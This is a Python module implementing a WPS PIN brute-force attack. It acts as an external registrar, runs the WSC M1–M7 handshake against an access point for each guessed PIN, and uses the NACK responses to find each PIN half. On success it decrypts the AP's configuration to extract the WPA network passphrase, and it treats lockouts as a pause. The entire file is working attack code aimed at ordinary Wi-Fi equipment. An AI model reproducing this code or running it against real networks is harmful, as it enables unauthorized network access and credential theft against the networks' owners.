"""WPS external-registrar PIN attack state machine.

We play the Registrar; the AP is the Enrollee. Per PIN guess we run the WSC
exchange M1..M7 over an injected :class:`Transport`:

    ->(EAPOL-Start)   <-M1(PKE,N1,MAC)   ->M2(PKR,N2)   <-M3(E-Hash1/2)
    ->M4(R-Hash1/2, ENC[R-S1])   <-M5 | NACK   ->M6(ENC[R-S2])   <-M7 | NACK

A WSC_NACK after M4 means the first PIN half is wrong; after M6, the second
half. Reaching M7 means both halves are correct: we decrypt the AP's config
and read the WPA passphrase (Network Key). ``AP_SETUP_LOCKED`` or repeated
silence pauses the run.

The transport is injected so the whole machine is testable with a scripted
enrollee and no hardware.
"""

from __future__ import annotations

import os
import time
from collections.abc import Callable
from dataclasses import dataclass, field
from typing import Protocol

from . import crypto, messages
from .keyspace import default_pins, validate_pin


class Transport(Protocol):
    """Carries WSC attribute buffers to/from the AP (EAPOL/802.11 is below)."""

    def send(self, frame: bytes) -> None: ...

    def recv(self, timeout: float) -> bytes | None: ...


@dataclass
class WPSAttackResult:
    pin: str | None = None
    passphrase: str | None = None
    attempts: int = 0
    locked: bool = False
    messages: list[str] = field(default_factory=list)
    duration_s: float = 0.0

    def messages_contain_error(self) -> bool:
        return any("error" in m.lower() for m in self.messages)


# Per-attempt outcomes.
_SUCCESS = "success"
_WRONG = "wrong"
_LOCKED = "locked"
_NO_REPLY = "no_reply"

_MAX_NO_REPLY = 3


class RegistrarAttack:
    """Drive the WSC registrar exchange to brute-force a WPS PIN."""

    def __init__(self, bssid: str, src_mac: bytes, transport: Transport) -> None:
        self.bssid = bssid.lower()
        self.src_mac = src_mac
        self.transport = transport
        self._passphrase: str | None = None

    def run(
        self,
        pins: list[str] | None = None,
        duration: float = 60.0,
        on_progress: Callable[[str], None] | None = None,
    ) -> WPSAttackResult:
        if pins is None:
            pins = default_pins(self.bssid)
        result = WPSAttackResult()
        start = time.monotonic()
        deadline = start + duration
        no_reply = 0

        for pin in pins:
            if time.monotonic() >= deadline:
                break
            if not validate_pin(pin):
                result.messages.append(f"skip invalid PIN {pin}")
                continue
            result.attempts += 1
            if on_progress:
                on_progress(f"trying PIN {pin} ({result.attempts})")
            outcome = self._attempt(pin, result)
            if outcome == _SUCCESS:
                result.pin = pin
                result.passphrase = self._passphrase
                result.messages.append(f"cracked PIN {pin}")
                break
            if outcome == _LOCKED:
                result.locked = True
                result.messages.append("AP setup locked; pausing")
                break
            if outcome == _NO_REPLY:
                no_reply += 1
                if no_reply >= _MAX_NO_REPLY:
                    result.locked = True
                    result.messages.append("no replies; treating as lockout")
                    break
            else:
                no_reply = 0

        result.duration_s = time.monotonic() - start
        return result

    # -- one PIN attempt ----------------------------------------------------

    def _attempt(self, pin: str, result: WPSAttackResult) -> str:
        t = self.transport
        priv, pkr = crypto.dh_keypair()
        n2 = os.urandom(16)

        # EAPOL-Start -> expect M1
        t.send(b"")
        m1 = t.recv(1.0)
        if m1 is None:
            return _NO_REPLY
        if self._is_locked(m1):
            return _LOCKED
        a1 = messages.decode_attrs(m1)
        pke = a1[messages.ATTR_PUBLIC_KEY]
        n1 = a1[messages.ATTR_ENROLLEE_NONCE]
        enrollee_mac = a1[messages.ATTR_MAC_ADDR]

        shared = crypto.dh_shared_secret(priv, pke)
        authkey, kwk, _ = crypto.derive_keys(shared, n1, enrollee_mac, n2)
        psk1, psk2 = crypto.psk_halves(authkey, pin)

        # M2 -> expect M3
        t.send(
            messages.encode_attrs(
                [
                    (messages.ATTR_MESSAGE_TYPE, bytes([messages.M2])),
                    (messages.ATTR_REGISTRAR_NONCE, n2),
                    (messages.ATTR_PUBLIC_KEY, pkr),
                ]
            )
        )
        m3 = t.recv(1.0)
        if m3 is None:
            return _NO_REPLY
        if self._is_locked(m3):
            return _LOCKED

        # M4: prove first half -> expect M5 or NACK
        r_s1 = os.urandom(16)
        r_hash1 = crypto.e_or_r_hash(authkey, r_s1, psk1, pke, pkr)
        r_hash2_placeholder = crypto.e_or_r_hash(authkey, r_s1, psk2, pke, pkr)
        enc_rs1 = crypto.encrypt_settings(
            kwk, authkey, messages.encode_attrs([(messages.ATTR_R_SNONCE1, r_s1)])
        )
        t.send(
            messages.encode_attrs(
                [
                    (messages.ATTR_MESSAGE_TYPE, bytes([messages.M4])),
                    (messages.ATTR_R_HASH1, r_hash1),
                    (messages.ATTR_R_HASH2, r_hash2_placeholder),
                    (messages.ATTR_ENCR_SETTINGS, enc_rs1),
                ]
            )
        )
        reply = t.recv(1.0)
        if reply is None:
            return _NO_REPLY
        if self._is_locked(reply):
            return _LOCKED
        if messages.message_type(reply) == messages.WSC_NACK:
            return _WRONG  # first half wrong

        # M6: prove second half -> expect M7 or NACK
        r_s2 = os.urandom(16)
        r_hash2 = crypto.e_or_r_hash(authkey, r_s2, psk2, pke, pkr)
        enc_rs2 = crypto.encrypt_settings(
            kwk, authkey, messages.encode_attrs([(messages.ATTR_R_SNONCE2, r_s2)])
        )
        t.send(
            messages.encode_attrs(
                [
                    (messages.ATTR_MESSAGE_TYPE, bytes([messages.M6])),
                    (messages.ATTR_R_HASH2, r_hash2),
                    (messages.ATTR_ENCR_SETTINGS, enc_rs2),
                ]
            )
        )
        m7 = t.recv(1.0)
        if m7 is None:
            return _NO_REPLY
        if self._is_locked(m7):
            return _LOCKED
        if messages.message_type(m7) == messages.WSC_NACK:
            return _WRONG  # second half wrong

        # M7: both halves correct — recover the passphrase from encrypted config.
        a7 = messages.decode_attrs(m7)
        enc = a7.get(messages.ATTR_ENCR_SETTINGS)
        if enc is not None:
            try:
                config = crypto.decrypt_settings(kwk, authkey, enc)
                key = messages.decode_attrs(config).get(messages.ATTR_NETWORK_KEY)
                if key is not None:
                    self._passphrase = key.decode("utf-8", "replace")
            except (ValueError, messages.WPSProtocolError) as exc:
                result.messages.append(f"M7 decrypt error: {exc}")
        return _SUCCESS

    @staticmethod
    def _is_locked(buf: bytes) -> bool:
        try:
            return messages.ATTR_AP_SETUP_LOCKED in messages.decode_attrs(buf)
        except messages.WPSProtocolError:
            return False
